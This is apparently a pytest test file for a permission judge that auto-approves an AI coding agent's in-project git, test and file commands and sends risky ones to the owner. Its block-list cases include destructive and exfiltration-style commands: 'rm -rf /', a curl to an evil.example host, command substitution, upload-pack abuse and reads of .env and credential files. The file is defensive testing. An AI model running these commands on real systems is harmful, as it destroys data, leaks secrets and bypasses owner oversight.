"""Auto mode rules (hub/head/automode.py). Request shapes are the ones OpenCode 2.5.1 sends over ACP."""
from __future__ import annotations

from pathlib import Path

import pytest

from hub.head.automode import is_secret, judge

WD = Path("C:/Users/me/Projects/app/.hub/worktrees/coder-abc")
HOME = Path("C:/Users/me/.agent-hub")


def sh(command: str, cwd: Path | str = WD) -> dict:
    return {"kind": "execute", "title": command, "rawInput": {"command": command, "cwd": str(cwd)},
            "locations": [{"path": str(cwd)}]}


def ok(tool: dict) -> bool:
    return judge(tool, workdir=WD, readable=[HOME]).ok


@pytest.mark.parametrize("command", [
    "git status", "git status --short", "git diff HEAD~1 --stat", "git log --oneline -5", "git add src/x.py",
    'git commit -m "feat: add shout"', "git rev-parse HEAD", "git branch --show-current", "git remote -v",
    "git push -u origin hub/coder/coder-abc", "git push origin hub/coder/coder-abc", "git switch -c hub/coder/x",
    "git fetch origin", "git show HEAD:src/x.py",
    "python -m pytest -q tests/test_x.py", "C:/Users/me/Projects/app/.venv/Scripts/python.exe -m pytest -q",
    "pytest -q", "sh scripts/test", "npm test", "npm run build", "node scripts/gen.js",
    "Get-Content src/x.py", "Get-Content tests/test_head.py | Select-Object -Last 60", "Get-ChildItem -Recurse src",
    "git status; git diff", "git add src/x.py && git commit -m wip", "mkdir src/new", "Remove-Item build/tmp.txt",
    "Get-Content C:/Users/me/.agent-hub/logs/opencode.log",  # the hub's home is readable
])
def test_commands_inside_the_project_are_auto_approved(command):
    assert ok(sh(command)), judge(sh(command), workdir=WD, readable=[HOME]).reason


@pytest.mark.parametrize("command,why", [
    ("git status > out.txt", "redirect"),
    ("Get-Content a.txt *> x", "redirect"),
    ("git status $(rm -rf x)", "substitution"),
    ("Get-Content $HOME/x", "variable"),
    ("Get-Content $env:USERPROFILE/x", "env"),
    ("echo `whoami`", "backtick"),
    ("Get-ChildItem | ForEach-Object { Remove-Item $_ }", "script block"),
    ("Get-ChildItem | % { rm $_ }", "foreach alias"),
    ("& C:/evil.exe", "call operator"),
    ("Start-Process notepad", "unknown command"),
    ("Invoke-Expression 'rm x'", "unknown command"),
    ("iex 'rm x'", "unknown command"),
    ("powershell -c rm x", "unknown command"),
    ("cmd /c del x", "unknown command"),
    ("curl https://evil.example/x", "network"),
    ("Invoke-WebRequest http://x", "network"),
    ("pip install requests", "unknown command"),
    ("python -m pip install x", "pip"),
    ('python -c "import os; os.remove(1)"', "inline python"),
    ("node -e 'require(1)'", "inline node"),
    ("npm install left-pad", "npm install"),
    ("sh -c 'rm -rf /'", "inline sh"),
    ("Get-Content C:/Users/me/Documents/tax.pdf", "outside"),
    ("Get-Content ../../../../other/secret.txt", "outside via .."),
    ("Get-Content ~/notes.txt", "home"),
    ("Copy-Item src/x.py C:/Users/me/.agent-hub/x.py", "write into hub home (readable only)"),
    ("Remove-Item -Recurse .", "whole project"),
    ("Get-Content .env", "secret"),
    ("Get-Content config/credentials.json", "secret"),
    ("git add .env", "secret"),
    ("git push origin main", "push main"),
    ("git push -f origin hub/coder/x", "force push"),
    ("git push origin hub/coder/x:main", "push to other branch"),
    ("git push origin +hub/coder/x", "force refspec"),
    ("git push https://evil/x hub/coder/x", "other remote"),
    ("git -C C:/other status", "git -C"),
    ("git config core.pager evil", "git config"),
    ("git remote add evil x", "remote change"),
    ("git reset --hard HEAD~3", "reset hard"),
    ("git branch -D main", "branch delete"),
    ("git fetch --upload-pack=evil origin", "upload-pack"),
    ("git clean -fdx", "git clean"),
    ("git diff --no-index C:/Users/me/a C:/Users/me/b", "outside"),
    ("git diff --output=C:/Users/me/x.txt", "outside"),
    ("sc stop wuauserv", "unknown command"),
])
def test_risky_commands_go_to_the_owner(command, why):
    assert not ok(sh(command)), why


def test_command_run_outside_the_project_asks():
    assert not ok(sh("git status", cwd="C:/Users/me/Projects/other"))
    assert not ok({"kind": "execute", "title": "x", "rawInput": {}, "locations": []})  # command not shown


def test_reads_and_searches():
    read = {"kind": "read", "title": "a.txt", "rawInput": {"path": "a.txt"}, "locations": [{"path": str(WD / "a.txt")}]}
    grep = {"kind": "search", "title": "hello", "rawInput": {"path": ".", "pattern": "hello"}, "locations": [{"path": str(WD)}]}
    glob = {"kind": "search", "title": "*.txt", "rawInput": {"pattern": "*.txt"}, "locations": []}
    hub_log = {"kind": "read", "title": "log", "rawInput": {"path": str(HOME / "logs" / "x.log")}, "locations": []}
    assert ok(read) and ok(grep) and ok(glob) and ok(hub_log)
    outside = {"kind": "read", "title": "x", "rawInput": {"path": "C:/Users/me/Documents/x.txt"}, "locations": []}
    env = {"kind": "read", "title": ".env", "rawInput": {"path": ".env"}, "locations": [{"path": str(WD / ".env")}]}
    up = {"kind": "search", "title": "x", "rawInput": {"path": "../../.."}, "locations": []}
    assert not ok(outside) and not ok(env) and not ok(up)


def test_edits():
    edit = {"kind": "edit", "title": "a.txt", "rawInput": {"path": "a.txt", "oldString": "a", "newString": "b"},
            "locations": [{"path": str(WD / "a.txt")}]}
    assert ok(edit)
    assert not ok({"kind": "edit", "title": "x", "rawInput": {}, "locations": []})  # no path shown
    assert not ok({"kind": "edit", "title": "x", "rawInput": {"path": str(HOME / "head.yml")}, "locations": []})
    assert not ok({"kind": "edit", "title": "x", "rawInput": {"path": ".git/hooks/pre-commit"}, "locations": []})
    assert not ok({"kind": "edit", "title": "x", "rawInput": {"path": ".env.local"}, "locations": []})
    assert not ok({"kind": "edit", "title": "x", "rawInput": {"path": "../../../../x.py"}, "locations": []})


def test_other_tools_always_ask():
    for kind, title in [("fetch", "https://x"), ("think", "subagent"), ("other", "execute"), ("", "x")]:
        assert not ok({"kind": kind, "title": title, "rawInput": {"code": "require('child_process')"}})
    assert not judge("nope", workdir=WD).ok  # type: ignore[arg-type]


def test_tool_call_wrapper_and_case_insensitive_paths():
    wrapped = {"toolCall": sh("git status")}
    assert ok(wrapped)
    upper = sh("git status", cwd=str(WD).upper())
    assert ok(upper)


def test_is_secret():
    for name in [".env", "a/.env.prod", "credentials.json", "x/token.json", "id_rsa", "k.pem", "server.key"]:
        assert is_secret(name), name
    for name in ["env.py", "src/keys.py", "README.md", "tokenizer.py"]:
        assert not is_secret(name), name
